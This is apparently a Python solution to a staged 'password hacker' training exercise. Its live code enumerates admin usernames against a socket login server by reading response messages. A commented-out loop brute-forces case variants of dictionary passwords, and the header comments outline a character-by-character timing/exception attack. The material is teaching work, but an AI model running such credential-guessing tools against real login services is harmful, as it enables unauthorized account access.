# Stage 1
# The algorithm is the following:
#   1. Create a new socket.
#   2. Connect to a host and a port using the socket.
#   3. Send a message from the third command line argument to the host using the socket.
#   4. Receive the server’s response.
#   5. Print the server’s response.
#   6. Close the socket.

# Stage 2
# In this stage, you should write a program that:
#   1. Parses the command line and gets two arguments that are IP address and port.
#   2. Tries different passwords until it finds the correct one.
#   3. Prints the password it found.

# Stage 3
# In this stage, you should write a program that:
#   1. Parses the command line and gets two arguments that are IP address and port.
#   2. Finds the correct password using the list of typical passwords.
#   3. Prints the password it found.

# Stage 4
# Your algorithm is the following:
#   1. Try all logins with any password.
#   2. When you find the login, try out every possible password of length 1.
#   3. When an exception occurs, you know that you found the first character of the password.
#   4. Use the found login and the found letter to find the second letter of the password.
#   5. Repeat until you receive the 'success' message.
#   6. Finally, your program should print the combination of login and password in JSON format.


from datetime import datetime
import itertools
import json
import logging
import socket
import string
import sys

BUFFER_SIZE = 1024
NAMES_FILE = '../data/hyperskill_admin_names.txt'
LOG_FILE = './log.txt'
SYMBOL_SET = string.ascii_letters + string.digits

def reconnect(hostname, port, old_socket=None):
    if old_socket:
        old_socket.shutdown(socket.SHUT_RDWR)
        old_socket.close()

    new_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    new_socket.connect((hostname, port))
    return new_socket


def set_logger(file = './log.txt', level=logging.INFO, reset=False):
    mode = 'w' if reset else 'a'
    logging.basicConfig(filename=file, filemode=mode, level=level)


set_logger(file=LOG_FILE, level=logging.DEBUG, reset=True)
logger = logging.getLogger(__name__)
logger.info(f'Started logging at {datetime.now().strftime("%Y-%m-%d %H:%M:%S")}')

hostname = sys.argv[1]
port = int(sys.argv[2])
user_found = False
user_name = ''
password_found = False
too_many_attempts = False
need_to_connect = True
server_socket = None
successful_password = None
dummy_password = 'foo'
password_length = 0
request = { 'password': dummy_password }

# First, get the admin name

with open(NAMES_FILE, 'r') as f:
    while not user_found:
        if need_to_connect:
            server_socket = reconnect(hostname, port, server_socket)
            need_to_connect = False

        user_name = f.readline(BUFFER_SIZE).strip()
        # Build JSON login request
        request['login'] = user_name
        logger.debug(request)
        # Guts of loop stay the same
        server_socket.send(json.dumps(request).encode())
        response = json.loads(server_socket.recv(BUFFER_SIZE).decode())
        logger.debug(response)
        if response['result'] == 'Wrong password!':
            user_found = True
        elif response['result'] == 'Too many attempts to connect!':
            too_many_attempts = True
            need_to_connect = True
        if user_found or too_many_attempts:
            break

    if user_found:
        print('Admin user is', user_name)


# Then reuse the password builder from stage 2
#
#
# Dictionary-based brute force generator
#with open(DICTIONARY_FILE, 'r') as f:
#    while not password_found:
#        if need_to_connect:
#            server_socket = reconnect(hostname, port, server_socket)
#            need_to_connect = False
#
#        while not password_found:
#            candidate = f.readline(BUFFER_SIZE).strip()
#            character_list = []
#            for c in candidate:
##                if c.isalpha():
#                    character_list.append([c.upper(), c.lower()])
#                else:
#                    character_list.append([c])
#            for password_chars in itertools.product(*character_list):
#                password = ''.join(password_chars)
#
#                # Guts of loop stay the same
#                server_socket.send(password.encode())
#                response = server_socket.recv(BUFFER_SIZE).decode()
#                if response == 'Connection success!':
#                    password_found = True
#                    successful_password = password
#                elif response == 'Too many attempts':
#                    too_many_attempts = True
#                    need_to_connect = True
#                if password_found or too_many_attempts:
#                    break
#
#        if password_found or too_many_attempts:
#            break
#
#    if password_found:
#        print(successful_password)
#
#    if server_socket is not None:
#        server_socket.close()
##